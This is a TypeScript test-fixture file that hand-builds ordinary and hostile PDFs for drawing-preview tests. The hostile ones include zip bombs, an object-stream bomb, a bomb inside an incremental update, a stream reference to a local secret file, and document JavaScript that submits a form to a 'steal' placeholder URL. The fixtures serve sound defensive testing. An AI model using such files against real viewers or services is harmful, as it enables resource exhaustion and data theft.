/**
 * Small hand-built PDFs for the drawing-preview tests: ordinary drawings and
 * hostile ones (zip bombs, filter chains, embedded JavaScript, huge pages).
 */
import { deflateSync } from "node:zlib";

/** An object body, or a stream: its dictionary entries (without << >>) and data. */
export type PdfObject = string | { dict: string; data: Buffer };

/** Builds a PDF from numbered objects (1 = catalog); `updates` appends incremental-update sections. */
export function buildPdf(objects: PdfObject[], updates: PdfObject[][] = []): Buffer {
    const parts: Buffer[] = [Buffer.from("%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", "latin1")];
    let length = parts[0].length;
    const push = (b: Buffer) => { parts.push(b); length += b.length; };
    const section = (objs: PdfObject[], firstNumber: number, prev?: number) => {
        const offsets: number[] = [];
        objs.forEach((o, i) => {
            offsets.push(length);
            const head = `${firstNumber + i} 0 obj\n`;
            if (typeof o === "string") push(Buffer.from(`${head}${o}\nendobj\n`, "latin1"));
            else push(Buffer.concat([Buffer.from(`${head}<< ${o.dict} /Length ${o.data.length} >>\nstream\n`, "latin1"), o.data, Buffer.from("\nendstream\nendobj\n")]));
        });
        const xrefAt = length;
        const rows = offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("");
        const size = firstNumber + objs.length;
        push(Buffer.from(`xref\n${firstNumber === 1 ? "0" : String(firstNumber)} ${firstNumber === 1 ? objs.length + 1 : objs.length}\n${firstNumber === 1 ? "0000000000 65535 f \n" : ""}${rows}`
            + `trailer\n<< /Size ${size} /Root 1 0 R${prev !== undefined ? ` /Prev ${prev}` : ""} >>\nstartxref\n${xrefAt}\n%%EOF\n`, "latin1"));
        return xrefAt;
    };
    let prev = section(objects, 1);
    let next = objects.length + 1;
    for (const update of updates) {
        prev = section(update, next, prev);
        next += update.length;
    }
    return Buffer.concat(parts);
}

const catalog = (extra = "") => `<< /Type /Catalog /Pages 2 0 R ${extra} >>`;
const pages = `<< /Type /Pages /Kids [3 0 R] /Count 1 >>`;
const page = (w: number, h: number) => `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 ${w} ${h}] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>`;
const font = `<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>`;
const flate = (content: string | Buffer) => ({ dict: "/Filter /FlateDecode", data: deflateSync(content) });

/** A drawing: lines and dimension labels on an A4 (or other) page, its content Flate-compressed. */
export function drawingPdf(options: { lines?: number; width?: number; height?: number } = {}): Buffer {
    const { lines = 200, width = 842, height = 595 } = options;
    let c = "0.5 w\n";
    let seed = 7;
    const rnd = () => (seed = (seed * 16807) % 2147483647) / 2147483647;
    for (let i = 0; i < lines; i++) c += `${(rnd() * width).toFixed(1)} ${(rnd() * height).toFixed(1)} m ${(rnd() * width).toFixed(1)} ${(rnd() * height).toFixed(1)} l S\n`;
    c += "BT /F1 12 Tf 40 40 Td (2714-1102 Plate) Tj ET\n";
    return buildPdf([catalog(), pages, page(width, height), flate(c), font]);
}

/** Opens with document JavaScript (OpenAction and the names tree) that would alert and submit a form. */
export function javascriptPdf(): Buffer {
    const js = `<< /S /JavaScript /JS (app.alert\\('x'\\); this.submitForm\\('http://example.invalid/steal'\\);) >>`;
    return buildPdf([catalog("/OpenAction 6 0 R /Names << /JavaScript << /Names [(a) 6 0 R] >> >>"), pages, page(595, 842), flate("BT /F1 24 Tf 100 700 Td (Hello) Tj ET\n"), font, js]);
}

/** A first page far bigger than PDF allows (scan passes; the renderer refuses). */
export const hugePagePdf = () => buildPdf([catalog(), pages, page(720_000, 720_000), flate("0 0 m 100 100 l S\n"), font]);

/** A content stream that inflates to `mb` megabytes of zeros. */
export const zipBombPdf = (mb = 100) => buildPdf([catalog(), pages, page(595, 842), flate(Buffer.alloc(mb * 1024 * 1024, 0x20)), font]);

/** A compressed object stream (ObjStm) holding a bomb: the objects inflate to `mb` megabytes. */
export function objectStreamBombPdf(mb = 80): Buffer {
    const filler = Buffer.alloc(mb * 1024 * 1024, 0x20);
    const objStm = { dict: "/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", data: deflateSync(Buffer.concat([Buffer.from("6 0 "), filler, Buffer.from("<< >>")])) };
    return buildPdf([catalog(), pages, page(595, 842), flate("0 0 m 10 10 l S\n"), font, objStm]);
}

/** A filter chain the scan can't vouch for: Flate then LZW. */
export const filterChainPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/Filter [/FlateDecode /LZWDecode]", data: deflateSync("whatever") }, font]);

/** An incremental update that adds a second page content stream (a bomb in the update when `bomb`). */
export function incrementalPdf(bomb = false): Buffer {
    const update: PdfObject[] = [bomb ? flate(Buffer.alloc(80 * 1024 * 1024, 0x20)) : flate("BT /F1 12 Tf 40 80 Td (rev B) Tj ET\n")];
    return buildPdf([catalog(), pages, page(842, 595), flate("0 0 m 400 300 l S\n"), font], [update]);
}

/** A stream with DecodeParms the scan doesn't know. */
export const oddParmsPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/Filter /FlateDecode /DecodeParms << /Predictor 12 /JBIG2Globals 9 0 R >>", data: deflateSync("0 0 m 1 1 l S\n") }, font]);

/** A stream whose data lives in another file (/F). */
export const externalStreamPdf = () => buildPdf([catalog(), pages, page(595, 842), { dict: "/F (C:/secret.txt)", data: Buffer.from("") }, font]);

/** An inline image compressed with LZW inside the page content. */
export const inlineLzwPdf = () => buildPdf([catalog(), pages, page(595, 842), flate("q 10 0 0 10 0 0 cm BI /W 1 /H 1 /CS /G /BPC 8 /F /LZW ID \x80\x0b\x60\x50 EI Q\n"), font]);

/** An encrypted file (its streams can't be checked). */
export const encryptedPdf = () => Buffer.from(buildPdf([catalog(), pages, page(595, 842), flate("0 0 m 1 1 l S\n"), font, "<< /Filter /Standard /V 1 /R 2 /O <00> /U <00> /P -4 >>"])
    .toString("latin1").replace("/Root 1 0 R", "/Root 1 0 R /Encrypt 6 0 R"), "latin1");

/** Not a PDF structure pdfjs can read. */
export const brokenPdf = () => Buffer.from("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 9 0 R >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF");
